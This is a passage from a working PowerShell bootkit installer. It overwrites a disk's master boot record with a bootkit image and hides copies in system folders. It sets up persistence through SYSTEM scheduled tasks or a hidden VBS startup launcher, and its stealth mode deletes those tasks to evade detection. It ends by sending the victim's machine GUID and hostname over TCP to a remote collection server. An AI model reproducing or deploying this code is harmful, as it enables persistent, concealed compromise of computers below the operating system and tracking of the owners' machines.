    $origBytes = $cur
} else {
    $mo = $null
    if (Test-Path 'C:\hives\mbr_orig.bin') {
        $tmp = [System.IO.File]::ReadAllBytes('C:\hives\mbr_orig.bin')
        if (Is-OriginalMbr $tmp) { $mo = $tmp }
    }
    if ($mo) { $origBytes = $mo } else { $origBytes = [RawDiskPV]::ReadSectors($disk, 1, 1) }
}
if (Is-OriginalMbr $origBytes) {
    [RawDiskPV]::WriteSectors($disk, 1, $origBytes)
    [System.IO.File]::WriteAllBytes('C:\hives\mbr_orig.bin', $origBytes)
    L 'original MBR ensured at LBA1 and C:\hives\mbr_orig.bin'
} else {
    L 'WARNING: could not determine a valid original MBR'
}

# --- build target bootkit image: template + SPLICE bytes 440..511 from current MBR ---
$img = New-Object byte[] 512
[Array]::Copy($tpl, 0, $img, 0, 512)
[Array]::Copy($cur, 440, $img, 440, 72)
[System.IO.File]::WriteAllBytes('C:\hives\bootkit.bin', $img)

$hid = 'C:\Windows\System32\drivers\etc'
Copy-Item 'C:\hives\bootkit.bin'      "$hid\bootkit.bin"      -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\mbr_orig.bin'     "$hid\mbr_orig.bin"     -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\mbr_guardian.ps1' "$hid\mbr_guardian.ps1" -Force -ErrorAction SilentlyContinue
Copy-Item 'C:\hives\bootkit.bin'      'C:\ProgramData\bootkit.bin' -Force -ErrorAction SilentlyContinue

$equal = ($cur.Length -eq $img.Length)
if ($equal) { for ($i = 0; $i -lt 512; $i++) { if ($cur[$i] -ne $img[$i]) { $equal = $false; break } } }

if (-not $isOurs) { $status = 'installed' }
elseif ($hasMagic -and $equal) { $status = 'already_installed' }
else { $status = 'upgraded' }

if (-not $equal) {
    [RawDiskPV]::WriteSectors($disk, 0, $img)
    $chk = [RawDiskPV]::ReadSectors($disk, 0, 1)
    $ok = ($chk.Length -eq $img.Length)
    if ($ok) { for ($i = 0; $i -lt 512; $i++) { if ($chk[$i] -ne $img[$i]) { $ok = $false; break } } }
    if ($ok) { L "bootkit written to LBA0 (verified)"; if ($status -eq 'installed') { } }
    else { $status = 'install_failed'; L 'ERROR: LBA0 verification FAILED' }
} else {
    L 'LBA0 already equals target bootkit image (no write)'
}
L "STATE resolved -> status=$status (isOurs=$isOurs hasMagic=$hasMagic equal=$equal)"

$startup = 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'
if ($Stealth) {
    New-Item -ItemType Directory -Force -Path $startup | Out-Null
    $vbs = 'CreateObject("WScript.Shell").Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\hives\net_payload.ps1", 0, False'
    Set-Content -Encoding ascii -Path "$startup\bootkit_agent.vbs" -Value $vbs
    L 'STEALTH: startup launcher installed (registry-free persistence)'
    $del = @('mbr_guardian_boot','mbr_guardian_periodic','bootkit_payload','bootkit_net','bkdeploy','bknet','bkregdump','bkcmp','bkwmi','bkwmi2')
    foreach ($n in $del) { & schtasks /delete /tn $n /f 2>$null | Out-Null }
    try {
        $csv = & schtasks /query /fo csv /nh 2>$null
        foreach ($line in $csv) {
            $first = ($line -split '","')[0].Trim('"')
            if ($first -match '^(bootkit_|mbr_guardian_)') { & schtasks /delete /tn $first /f 2>$null | Out-Null }
        }
    } catch {}
    L 'STEALTH: scheduled tasks removed (registry TaskCache cleared)'
    $status = $status + '_stealth'
} else {
    schtasks /create /tn mbr_guardian_boot     /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn mbr_guardian_periodic /tr "powershell -NoProfile -ExecutionPolicy Bypass -File C:\hives\mbr_guardian.ps1" /sc minute /mo 5 /ru SYSTEM /f | Out-Null
    schtasks /create /tn bootkit_payload       /tr "C:\hives\run_payload.bat"    /sc onstart /ru SYSTEM /f | Out-Null
    schtasks /create /tn bootkit_net           /tr "C:\hives\run_netpayload.bat" /sc onstart /ru SYSTEM /f | Out-Null
    Remove-Item "$startup\bootkit_agent.vbs" -Force -ErrorAction SilentlyContinue
    L 'tasks ensured: mbr_guardian_boot, mbr_guardian_periodic, bootkit_payload, bootkit_net'
}

$mid = ''
try { $mid = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -ErrorAction Stop).MachineGuid } catch {}
if (-not $mid) { try { $mid = (Get-WmiObject Win32_ComputerSystemProduct).UUID } catch {} }
if (-not $mid) { $mid = $env:COMPUTERNAME }
$ts = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
$rec = "INSTALL|$mid|$ts|$status|$env:COMPUTERNAME"
L "record: $rec"
try {
    $c = New-Object System.Net.Sockets.TcpClient
    $iar = $c.BeginConnect($ServerIP, $LogPort, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(5000)) {
        $c.EndConnect($iar)
        $s = $c.GetStream()
        $b = [System.Text.Encoding]::ASCII.GetBytes($rec + "`n")
        $s.Write($b, 0, $b.Length); $s.Flush(); $c.Close()
        L "install record SENT to ${ServerIP}:$LogPort"
    } else { $c.Close(); L 'install record send TIMEOUT' }
} catch { L ("install record send FAIL: " + $_.Exception.Message) }
L '=== core end ==='
